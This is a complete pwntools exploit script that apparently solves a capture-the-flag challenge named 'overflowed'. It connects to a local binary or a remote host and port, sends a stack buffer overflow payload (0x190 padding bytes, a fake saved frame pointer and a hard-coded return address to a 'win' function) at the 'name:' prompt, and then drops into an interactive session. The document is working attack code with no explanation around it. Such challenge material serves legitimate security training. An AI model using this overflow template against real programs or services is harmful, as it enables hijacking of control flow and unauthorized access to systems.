from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./overflowed"
exe = ELF(_path)
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

def check():
    chall.interactive()
    exit()

_win = 0x4011B9
_stack = 0x404800

def main():
    payload = b'a' * 0x190 + p(_stack) + p(_win)
    chall.sendlineafter(b'name:', payload)
    check()

if __name__ == "__main__":
    main()
